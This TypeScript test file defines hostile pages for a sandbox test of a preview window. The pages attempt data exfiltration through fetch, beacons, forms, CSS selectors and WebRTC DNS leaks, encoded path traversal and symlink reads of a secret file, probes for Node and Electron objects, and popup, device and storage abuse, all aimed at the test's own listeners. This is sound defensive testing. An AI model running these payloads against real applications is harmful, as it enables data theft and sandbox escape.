// The hostile pages of the page test (see run.mjs). Each one tries to reach something it must not.
// `must`: the unprotected control run has to show the attack working, or the test fails (it would prove nothing).
// A hit is any of: a connection or datagram at the attack's own listeners, a lookup of its own name, `window.__hit`,
// `probe` being true, or an event the harness sees (a window, a download, a device chooser, a request to open a program).

export interface Ctx {
  /** This attack's own HTTP listener (it also takes WebSocket, raw TCP and TLS connections). */
  http: string;
  ws: string;
  port: number;
  /** This attack's own UDP listener. */
  udp: number;
  /** A name only this attack uses: looking it up is a leak. */
  dns: string;
  /** A file outside the page's folder, and its folder. */
  secret: string;
  outside: string;
  /** The stand-in for the app's own page. */
  appFile: string;
}

export interface Attack {
  id: string;
  group: 'network' | 'files' | 'app' | 'ui' | 'storage';
  must?: boolean;
  /** Why the control cannot show it working here, so it is not required to. It is still run, and shown as "not proven". */
  unprovable?: string;
  /** It looks up its own name: also run in the lookup run (run.mjs), where the control has to show the lookup when this is 'must'. */
  lookup?: 'must' | 'try';
  /** In the control only, the page is opened with Node and a preload, so that the probe has something to find. */
  node?: boolean;
  /** Why it is not run at all. It stays in the table as "not proven". */
  skip?: string;
  body?: (c: Ctx) => string;
  /** Files of the page's folder. */
  files?: (c: Ctx) => Record<string, string>;
  /** Links in the page's folder: name to target. */
  links?: (c: Ctx) => Record<string, string>;
  /** Run after the load as if the person had clicked. */
  gesture?: (c: Ctx) => string;
  probe?: string;
  wait?: number;
}

const s = (code: string): string => `<script>${code.replaceAll('</script', '<\\/script')}</script>`;
const q = JSON.stringify;
const HIT = 'window.__hit=true';

const net = (id: string, body: (c: Ctx) => string, extra: Partial<Attack> = {}): Attack => ({ id, group: 'network', must: true, body, ...extra });
const js = (id: string, code: (c: Ctx) => string, extra: Partial<Attack> = {}): Attack => net(id, (c) => s(code(c)), extra);

// Workers and peers are kept in a variable: without one Chromium may collect them before they do anything.

/** Creates an element with attributes and adds it. */
const add = (tag: string, attrs: Record<string, string>): string => `{const e=document.createElement(${q(tag)});${Object.entries(attrs)
  .map(([k, v]) => `e.setAttribute(${q(k)},${q(v)});`)
  .join('')}document.body.appendChild(e);}`;

const peer = (server: string): string =>
  `(async()=>{const p=window.__p=new RTCPeerConnection({iceServers:[{urls:${q(server)},username:'u',credential:'p'}]});p.createDataChannel('x');await p.setLocalDescription(await p.createOffer());})().catch(()=>{});`;

/** A connection with itself, then one more candidate for the other side: Chromium checks it on the network. */
const remoteCandidate = (candidate: string): string => `(async()=>{
const a=window.__a=new RTCPeerConnection(),b=window.__b=new RTCPeerConnection();a.createDataChannel('x');
await a.setLocalDescription(await a.createOffer());await b.setRemoteDescription(a.localDescription);
await b.setLocalDescription(await b.createAnswer());await a.setRemoteDescription(b.localDescription);
await a.addIceCandidate({candidate:${q(candidate)},sdpMid:'0',sdpMLineIndex:0});
})().catch(()=>{});`;

const fetchIt = (url: string): string => `fetch(${q(url)},{mode:'no-cors'}).catch(()=>{})`;
const frame = (props: string, after = ''): string => `{const f=document.createElement('iframe');${props}document.body.appendChild(f);${after}}`;
const jsUrl = (code: string): string => `f.src='javascript:'+encodeURIComponent(${q(`${code};void 0`)});`;
const srcdoc = (code: string): string => `f.srcdoc=${q(`<script>${code}</script>`)};`;

const ALL_NETWORK: Attack[] = [
  js('fetch', (c) => fetchIt(`${c.http}/x`)),
  js('https', (c) => fetchIt(`https://127.0.0.1:${c.port}/x`)),
  js('xhr', (c) => `const x=new XMLHttpRequest();x.open('GET',${q(`${c.http}/x`)});x.send();`),
  js('beacon', (c) => `navigator.sendBeacon(${q(`${c.http}/x`)},'secret')`),
  net('ping', (c) => `<a id="a" href="#p" ping="${c.http}/x">a</a>${s("document.getElementById('a').click()")}`),
  net('img', (c) => `<img src="${c.http}/x.png">`),
  net('css-bg', (c) => `<div style="width:9px;height:9px;background:url(${c.http}/x.png)">a</div>`),
  net('css-import', (c) => `<style>@import url(${c.http}/x.css);</style>`),
  net('font-face', (c) => `<style>@font-face{font-family:z;src:url(${c.http}/x.woff2)}p{font-family:z}</style><p>text</p>`),
  net('script-src', (c) => `<script src="${c.http}/x.js"></script>`),
  net('video', (c) => `<video src="${c.http}/x.mp4" preload="auto"></video>`),
  net('audio', (c) => `<audio src="${c.http}/x.mp3" preload="auto"></audio>`),
  net('iframe-http', (c) => `<iframe src="${c.http}/x"></iframe>`),
  net('object', (c) => `<object data="${c.http}/x" type="text/html"></object>`),
  net('embed', (c) => `<embed src="${c.http}/x" type="text/html">`),
  net('form-get', (c) => `<form id="f" action="${c.http}/x"><input name="s" value="secret"></form>${s("document.getElementById('f').submit()")}`),
  net('form-post', (c) => `<form id="f" method="post" action="${c.http}/x"><input name="s" value="secret"></form>${s("document.getElementById('f').submit()")}`),
  js('websocket', (c) => `new WebSocket(${q(`${c.ws}/x`)})`),
  js('eventsource', (c) => `new EventSource(${q(`${c.http}/x`)})`),
  js('webtransport', (c) => `const t=new WebTransport(${q(`https://127.0.0.1:${c.udp}/x`)});t.ready.catch(()=>{});t.closed.catch(()=>{});`),
  js('rtc-stun', (c) => peer(`stun:127.0.0.1:${c.udp}`)),
  js('rtc-turn-tcp', (c) => peer(`turn:127.0.0.1:${c.port}?transport=tcp`)),
  js('rtc-ice-dns', (c) => peer(`stun:${c.dns}:${c.udp}`), { lookup: 'must' }),
  js('rtc-localips', () => `(async()=>{const p=window.__p=new RTCPeerConnection();p.onicecandidate=(e)=>{const a=e.candidate&&e.candidate.candidate.split(' ')[4];if(a&&!a.endsWith('.local'))${HIT}};p.createDataChannel('x');await p.setLocalDescription(await p.createOffer());})().catch(()=>{});`),
  js('rtc-turn-dns', (c) => peer(`turn:${c.dns}:${c.port}?transport=tcp`), { lookup: 'must' }),
  js('rtc-candidate-ip', (c) => remoteCandidate(`candidate:1 1 udp 2122260223 127.0.0.1 ${c.udp} typ host`)),
  js('rtc-candidate-tcp', (c) => remoteCandidate(`candidate:1 1 tcp 1518280447 127.0.0.1 ${c.port} typ host tcptype passive`)),
  // Sends no packet here: only the lookup run sees it.
  js('rtc-candidate-dns', (c) => remoteCandidate(`candidate:1 1 udp 2122260223 ${c.dns} ${c.udp} typ host`), { lookup: 'must' }),
  { id: 'rtc-candidate-local', group: 'network', skip: 'a .local name is asked on the local network' },
  js('location', (c) => `location.href=${q(`${c.http}/x`)}`),
  js('meta-refresh', (c) => add('meta', { 'http-equiv': 'refresh', content: `0;url=${c.http}/x` })),
  net('meta-refresh-static', (c) => `<meta http-equiv="refresh" content="0;url=${c.http}/x">`),
  net('link-click', (c) => `<a id="a" href="${c.http}/x">a</a>${s("document.getElementById('a').click()")}`),
  js('redirect-fetch', (c) => fetchIt(`${c.http}/redirect`)),
  net('redirect-img', (c) => `<img src="${c.http}/redirect">`),
  net('redirect-script', (c) => `<script src="${c.http}/redirect"></script>`),
  js('redirect-location', (c) => `location.href=${q(`${c.http}/redirect`)}`),
  net('img-dns', (c) => `<img src="http://${c.dns}:${c.port}/x.png">`, { lookup: 'must' }),
  js('dns-prefetch', (c) => add('link', { rel: 'dns-prefetch', href: `//${c.dns}` }), { lookup: 'must' }),
  net('dns-prefetch-static', (c) => `<link rel="dns-prefetch" href="//${c.dns}">`, { lookup: 'must' }),
  net('dns-prefetch-meta-on', (c) => `<meta http-equiv="x-dns-prefetch-control" content="on"><link rel="dns-prefetch" href="//${c.dns}"><a href="//${c.dns}/x">a</a>`, { lookup: 'must' }),
  net('preconnect', (c) => s(add('link', { rel: 'preconnect', href: c.http })), { must: false }),
  net('preconnect-static', (c) => `<link rel="preconnect" href="${c.http}">`, { must: false }),
  net('preconnect-crossorigin', (c) => `<link rel="preconnect" href="${c.http}" crossorigin>`, { must: false }),
  net('preconnect-header', (c) => `<meta http-equiv="link" content="<${c.http}>; rel=preconnect">`, { must: false }),
  net('preconnect-dns', (c) => `<link rel="preconnect" href="https://${c.dns}">`, { must: false, lookup: 'try' }),
  js('prefetch', (c) => add('link', { rel: 'prefetch', href: `${c.http}/x` })),
  js('preload', (c) => add('link', { rel: 'preload', as: 'fetch', href: `${c.http}/x`, crossorigin: 'anonymous' })),
  js('modulepreload', (c) => add('link', { rel: 'modulepreload', href: `${c.http}/x.js` })),
  net('prerender', (c) => `<link rel="prerender" href="${c.http}/x">`, { must: false }),
  net('speculation', (c) => `<script type="speculationrules">{"prerender":[{"source":"list","urls":["${c.http}/x"]}]}</script>`, { must: false }),
  net('favicon', (c) => `<link rel="icon" href="${c.http}/favicon.ico">`, { must: false }),
  net('manifest', (c) => `<link rel="manifest" href="${c.http}/m.json">`, { must: false }),
  js('sw-register', () => `navigator.serviceWorker&&navigator.serviceWorker.register('sw.js').then(()=>{${HIT}}).catch(()=>{})`, { must: false, files: () => ({ 'sw.js': '' }) }),
  js('worker', () => "window.__w=new Worker('w.js')", { files: (c) => ({ 'w.js': fetchIt(`${c.http}/x`) }) }),
  js('shared-worker', () => "window.__w=new SharedWorker('w.js')", { files: (c) => ({ 'w.js': fetchIt(`${c.http}/x`) }) }),
  js('blob-worker', (c) => `window.__w=new Worker(URL.createObjectURL(new Blob([${q(fetchIt(`${c.http}/x`))}],{type:'text/javascript'})))`),
  js('data-iframe', (c) => frame(`f.src=${q(`data:text/html,<script>${fetchIt(`${c.http}/x`)}</script>`)};`)),
  js('srcdoc-iframe', (c) => frame(srcdoc(fetchIt(`${c.http}/x`)))),
  js('aboutblank-iframe', (c) => frame('', `f.contentWindow.fetch(${q(`${c.http}/x`)},{mode:'no-cors'}).catch(()=>{});`)),
  js('blob-nav', (c) => `location.href=URL.createObjectURL(new Blob([${q(`<img src="${c.http}/x">`)}],{type:'text/html'}))`),
  js('data-nav', (c) => `location.href=${q(`data:text/html,<img src="${c.http}/x">`)}`, { must: false }),
  js('dynamic-import', (c) => `import(${q(`${c.http}/x.js`)}).catch(()=>{})`),
  net('svg-external', (c) => `<svg width="20" height="20"><image href="${c.http}/x.png" width="10" height="10"/></svg>`),
  net('css-attr-exfil', (c) => `<input value="secret"><style>input[value^="s"]{background:url(${c.http}/s)}</style>`),
  js('window-name', (c) => `window.name='secret';location.href=${q(`${c.http}/x`)}`),
  js('rtc-child-srcdoc', (c) => frame(srcdoc(peer(`stun:${c.dns}:${c.udp}`))), { lookup: 'must' }),
  js('rtc-child-jsurl', (c) => frame(jsUrl(peer(`stun:${c.dns}:${c.udp}`))), { lookup: 'must' }),
  js('rtc-child-write', (c) => frame('', `const d=f.contentDocument;d.open();d.write(${q(`<script>${peer(`stun:${c.dns}:${c.udp}`)}</script>`)});d.close();`), { lookup: 'must' }),
  js('rtc-jsurl-nested', (c) => frame(jsUrl(frame(jsUrl(peer(`stun:${c.dns}:${c.udp}`))))), { lookup: 'must' }),
  js('rtc-turn-dot', (c) => peer(`turn:${c.dns}.:${c.port}?transport=tcp`), { lookup: 'must' }),
];

/** WebRTC starts on the network well after the load, more so on a busy machine. */
export const NETWORK: Attack[] = ALL_NETWORK.map((a) => (a.id.startsWith('rtc-') ? { ...a, wait: 3000 } : a));

/** The folder of every page is `<pages>/<id>/`; `<pages>/secret.js` and the outside folder hold what must not be read. */
const file = (id: string, src: (c: Ctx) => string, extra: Partial<Attack> = {}): Attack => ({ id, group: 'files', must: false, body: (c) => `<script src="${src(c)}"></script>`, ...extra });
const windowsOnly = process.platform === 'win32' ? undefined : 'Windows only';

export const FILES: Attack[] = [
  file('trav-dotdot', () => '../secret.js'),
  file('trav-enc-dots', () => '%2e%2e/secret.js'),
  file('trav-enc-slash', () => '..%2Fsecret.js', { must: true }),
  file('trav-backslash', () => '..%5Csecret.js'),
  file('trav-double', () => '%252e%252e%252fsecret.js'),
  file('trav-slashenc', () => '%2e%2e%2fsecret.js', { must: true }),
  file('trav-sub', () => 'sub/..%2F..%2Fsecret.js', { must: true, files: () => ({ 'sub/a.txt': '' }) }),
  // A Windows path starts with its drive, others with the slash that has to travel encoded.
  file('abs-path', (c) => `${process.platform === 'win32' ? '' : '%2F'}${encodeURIComponent(c.secret)}`, { must: true }),
  file('symlink-file', () => 'link.js', { must: true, links: (c) => ({ 'link.js': c.secret }) }),
  file('symlink-dir', () => 'linkdir/secret.js', { must: true, links: (c) => ({ linkdir: c.outside }) }),
  file('file-hosts', (c) => `file://localhost${c.secret}`),
  file('file-root', (c) => `file://${c.secret}`),
  { id: 'file-root-png', group: 'files', body: (c) => `<img id="i" src="file://${c.outside}/secret.png">`, probe: "document.getElementById('i').naturalWidth>0" },
  { id: 'file-location', group: 'files', body: (c) => s(`location.href=${q(`file://${c.outside}/secret.html`)}`), probe: "location.protocol==='file:'" },
  file('hidden', () => '.hidden.js', { must: true, files: () => ({ '.hidden.js': HIT }) }),
  file('sibling-json', () => 'data.json', { must: true, files: () => ({ 'data.json': HIT }) }),
  file('sibling-md', () => 'notes.md', { must: true, files: () => ({ 'notes.md': HIT }) }),
  file('sibling-html', () => 'other.html', { files: () => ({ 'other.html': HIT }) }),
  file('other-id', () => 'coa-preview://other-host/secret.js', { must: true }),
  // The harness opens a second page and puts its address in place of this one.
  { id: 'second-preview', group: 'files', must: true },
  // The harness swaps a file and a folder for links from another thread while the page keeps asking for them.
  { id: 'race-file', group: 'files', must: true, wait: 2500 },
  { id: 'race-dir', group: 'files', must: true, wait: 2500 },
  // Windows only. The junction and the folder link are made by the harness like any link.
  file('win-junction', () => 'junction/secret.js', { skip: windowsOnly, links: (c) => ({ junction: c.outside }) }),
  file('win-data-stream', () => 'data.json::$DATA', { skip: windowsOnly, files: () => ({ 'data.json': HIT }) }),
  file('win-short-name', () => 'LONGSE~1.JSO', { skip: windowsOnly, files: () => ({ 'long-secret-name.json': HIT }) }),
];

const app = (id: string, code: (c: Ctx) => string, extra: Partial<Attack> = {}): Attack => ({ id, group: 'app', body: (c) => s(code(c)), ...extra });
const has = (id: string, expr: string, extra: Partial<Attack> = {}): Attack => ({ id, group: 'app', probe: expr, ...extra });
const NODE: Partial<Attack> = { must: true, node: true };

export const APP: Attack[] = [
  has('window-coa', "typeof window.coa!=='undefined'", NODE),
  has('require', "typeof require!=='undefined'", NODE),
  has('process', "typeof process!=='undefined'", NODE),
  has('module', "typeof module!=='undefined'", NODE),
  has('ipcRenderer', "typeof ipcRenderer!=='undefined'||typeof electron!=='undefined'", NODE),
  has('window-parent', 'window.parent!==window'),
  has('window-top', 'window.top!==window'),
  has('window-opener', 'window.opener!==null'),
  app('postmessage', () => "if(window.parent!==window)window.parent.postMessage('hi','*')"),
  app('chrome-url', () => "location.href='chrome://version'", { probe: "location.protocol==='chrome:'" }),
  app('devtools-url', () => "location.href='devtools://devtools/bundled/inspector.html'", { probe: "location.protocol==='devtools:'" }),
  app('app-file-url', (c) => `const e=document.createElement('script');e.src=${q(c.appFile.replace(/\.html$/, '.js'))};document.body.appendChild(e)`),
  app('app-file-location', (c) => `location.href=${q(c.appFile)}`, { probe: "location.protocol==='file:'" }),
  app('top-navigate-app', (c) => `top.location.href=${q(`${c.http}/app`)}`, { must: true }),
  app('external-proto', () => "location.href='coa-no-such-program:open'", { must: true }),
  app('proto-pollution', () => 'Object.prototype.coaPolluted=1'),
];

const ui = (id: string, extra: Partial<Attack>): Attack => ({ id, group: 'ui', ...extra });
const flag = (expr: string): string => `${expr}.then(()=>{${HIT}}).catch(()=>{});0`;
const granted = (name: string): string => `navigator.permissions.query(${name}).then((r)=>{if(r.state==='granted')${HIT}}).catch(()=>{});0`;
const download = (href: string): string => `{const a=document.createElement('a');a.href=${href};a.download='x.txt';document.body.appendChild(a);a.click();}0`;
const keyPage = s("window.__got=false;addEventListener('keydown',(e)=>{e.preventDefault();window.__got=true})");
const DIALOG = 'would open a real dialog if the guard failed';
const CLIPBOARD = 'would write or read the real clipboard';

export const UI: Attack[] = [
  ui('open-script', { must: true, body: (c) => s(`window.open(${q(`${c.http}/x`)})`) }),
  ui('open-click', { must: true, gesture: (c) => `window.open(${q(`${c.http}/x`)});0` }),
  ui('target-blank', { must: true, body: (c) => `<a id="a" target="_blank" href="${c.http}/x">a</a>`, gesture: () => "document.getElementById('a').click();0" }),
  ui('dl-blob', { must: true, gesture: () => download("URL.createObjectURL(new Blob(['x']))") }),
  ui('dl-data', { must: true, gesture: () => download("'data:text/plain,x'") }),
  ui('alert', { skip: DIALOG }),
  ui('confirm', { skip: DIALOG }),
  ui('prompt', { skip: DIALOG }),
  ui('print', { skip: DIALOG }),
  ui('fullscreen', { must: true, gesture: () => 'document.documentElement.requestFullscreen().catch(()=>{});0', probe: '!!document.fullscreenElement' }),
  ui('pointerlock', { gesture: () => 'document.body.requestPointerLock();0', probe: '!!document.pointerLockElement' }),
  ui('keyboardlock', { must: true, gesture: () => flag('navigator.keyboard.lock()') }),
  // The control refuses what would act on this computer and counts the request (geolocation too). The rest only ask whether the
  // permission would be given. Nothing is used, so the system never asks the person.
  ui('notification', { gesture: () => granted("{name:'notifications'}") }),
  ui('geolocation', { must: true, gesture: () => 'navigator.geolocation.getCurrentPosition(()=>{},()=>{});0' }),
  ui('getusermedia', { must: true, gesture: () => `${granted("{name:'camera'}")};${granted("{name:'microphone'}")}` }),
  ui('displaymedia', { must: true, gesture: () => flag('navigator.mediaDevices.getDisplayMedia()') }),
  ui('filepicker', { must: true, probe: "[typeof showOpenFilePicker,typeof showSaveFilePicker,typeof showDirectoryPicker].includes('function')" }),
  // Only asked whether they are there: nothing is opened.
  ui('pip-video', { must: true, probe: 'document.pictureInPictureEnabled===true' }),
  ui('pip-document', { must: true, probe: "typeof documentPictureInPicture!=='undefined'" }),
  ui('local-fonts', { must: true, probe: "typeof queryLocalFonts==='function'" }),
  ui('eyedropper', { must: true, probe: "typeof EyeDropper==='function'" }),
  // An adapter is what gives the graphics process work. A computer without one cannot show it in the control.
  ui('webgpu', { wait: 2500, body: () => s(`navigator.gpu&&navigator.gpu.requestAdapter().then((a)=>{if(a)${HIT}})`) }),
  ui('file-input', { skip: 'known and left open: a click on a file field opens the system file window' }),
  ui('idle', { must: true, gesture: () => flag("IdleDetector.requestPermission().then((r)=>r==='granted'?new IdleDetector().start():Promise.reject())") }),
  ui('usb', { must: true, gesture: () => flag('navigator.usb.requestDevice({filters:[]})') }),
  ui('hid', { must: true, gesture: () => flag("navigator.hid.requestDevice({filters:[]}).then((d)=>d.length?d:Promise.reject())") }),
  ui('serial', { gesture: () => flag('navigator.serial.requestPort()') }),
  ui('bluetooth', { probe: "!!navigator.bluetooth" }),
  ui('window-close', { must: true, wait: 2500, body: () => s('setTimeout(()=>window.close(),300)') }),
  ui('window-move', { body: () => s('window.__x=screenX;moveTo(screenX+40,screenY+40)'), probe: 'screenX!==window.__x' }),
  ui('focus-steal', { body: () => `<input id="i">${s("setInterval(()=>{window.focus();document.getElementById('i').focus()},50)")}` }),
  ui('keyboard-escape', { must: true, body: () => keyPage }),
  ui('keyboard-f6', { must: true, body: () => keyPage }),
  ui('beforeunload', { must: true, gesture: () => "addEventListener('beforeunload',(e)=>{e.preventDefault();e.returnValue='stay'});0" }),
  ui('clip-read', { must: true, gesture: () => granted("{name:'clipboard-read'}") }),
  ui('clip-copy-gesture', { skip: CLIPBOARD }),
  ui('clip-copy-nogesture', { skip: CLIPBOARD }),
  ui('clip-paste', { skip: CLIPBOARD }),
  ui('clip-writetext', { skip: CLIPBOARD }),
];

/** Writes with every storage a page has; `__hit` when any keeps something. */
const WRITE = `(async()=>{const ok=()=>{${HIT}};
try{localStorage.setItem('k','v');ok()}catch{}
try{sessionStorage.setItem('k','v');ok()}catch{}
try{document.cookie='k=v';if(document.cookie)ok()}catch{}
try{const r=indexedDB.open('d');r.onsuccess=ok}catch{}
try{await (await caches.open('c')).put('https://a.test/x',new Response('v'));ok()}catch{}
try{await navigator.storage.getDirectory();ok()}catch{}
})()`;

export const STORAGE: Attack[] = [
  { id: 'storage-write', group: 'storage', must: true, body: () => s(WRITE) },
  // The harness opens a first page that writes, then this one reads.
  { id: 'storage-new-preview', group: 'storage', body: () => s("try{if(localStorage.getItem('k'))window.__hit=true}catch{}") },
];

/** Why the control does not show an attack working here. It is run all the same, and shown with this as "not proven". */
const because = (reason: string, ...ids: string[]): [string, string][] => ids.map((id) => [id, reason]);
const UNPROVABLE = new Map<string, string>([
  ...because('no connection for a preconnect link here, even with no guards', 'preconnect', 'preconnect-static', 'preconnect-crossorigin', 'preconnect-header'),
  ...because('no lookup for a preconnect link here, even with no guards', 'preconnect-dns'),
  ...because('no request for a prerender here, even with no guards', 'prerender', 'speculation'),
  ...because('no request for it here, even with no guards', 'favicon', 'manifest'),
  ...because('no service worker registers on this scheme, even with no guards', 'sw-register'),
  ...because('the page is not taken to a data: address, even with no guards', 'data-nav'),
  ...because('the address is cleared of dot segments before it is asked', 'trav-dotdot', 'trav-enc-dots'),
  ...because('a backslash separates names on Windows only', 'trav-backslash'),
  ...because('decoded once it is only the name of a file that is not there', 'trav-double'),
  ...because('a page of this scheme gets no file: address, even with no guards', 'file-hosts', 'file-root', 'file-root-png', 'file-location', 'app-file-url', 'app-file-location'),
  ...because('a page shown alone has no parent or opener, guards or not', 'window-parent', 'window-top', 'window-opener', 'postmessage'),
  ...because('the address is not opened for a page, even with no guards', 'chrome-url', 'devtools-url'),
  ...because("the page's objects are in another process than the main one, guards or not", 'proto-pollution'),
  ...because('no request for it reaches the control here, in a window never shown', 'pointerlock'),
  ...because('a page cannot move a view inside a window, guards or not', 'window-move'),
  ...because('no page takes the focus inside a window that is never shown', 'focus-steal'),
  ...because('each page of the control has a session and an address of its own too', 'storage-new-preview'),
]);

export const ATTACKS: Attack[] = [...NETWORK, ...FILES, ...APP, ...UI, ...STORAGE].map((a) => ({ unprovable: UNPROVABLE.get(a.id), ...a }));
export const WRITE_PAGE = s(WRITE);
